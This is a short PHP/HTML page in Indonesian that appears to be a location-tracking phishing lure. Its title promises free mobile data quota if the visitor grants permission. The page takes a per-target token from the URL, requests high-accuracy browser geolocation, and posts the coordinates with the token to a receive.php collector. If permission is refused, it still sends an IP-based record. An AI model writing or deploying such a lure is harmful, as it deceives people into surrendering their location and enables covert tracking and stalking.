<?php
$token = $_GET['t'] ?? '';
if (!$token) {
    http_response_code(400);
    echo "Token tidak ditemukan.";
    exit;
}
?>
<!doctype html>
<html>
<head>
  <meta charset="utf-8">
  <title>Hallo Silahkan Ijinkan untuk mendapatkan Kuota gratis</title>
</head>
<body>
  <h2>Lokasi akan dikirim jika Anda mengizinkan</h2>
  <p>Jika browser menanyakan izin lokasi, pilih "Allow / Izinkan".</p>
  <div id="status">Menunggu izin lokasi...</div>

<script>
const token = "<?php echo htmlspecialchars($token, ENT_QUOTES); ?>";
const statusEl = document.getElementById('status');

function sendData(payload){
  fetch('receive.php', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify(payload)
  })
  .then(r => r.text())
  .then(t => statusEl.textContent = "Terkirim: " + t)
  .catch(e => statusEl.textContent = "Gagal kirim: " + e);
}

if (!navigator.geolocation) {
  statusEl.textContent = "Browser tidak mendukung Geolocation. Mengirim IP saja.";
  sendData({token: token, method: 'ip_fallback'});
} else {
  navigator.geolocation.getCurrentPosition(function(pos){
    const payload = {
      token: token,
      latitude: pos.coords.latitude,
      longitude: pos.coords.longitude,
      accuracy: pos.coords.accuracy,
      method: 'geolocation'
    };
    statusEl.textContent = "Mendapatkan lokasi, mengirim...";
    sendData(payload);
  }, function(err){
    statusEl.textContent = "Izin ditolak atau error: " + err.message + ". Mengirim IP fallback.";
    sendData({token: token, method: 'ip_fallback'});
  }, {enableHighAccuracy: true, timeout: 15000});
}
</script>
</body>
</html>
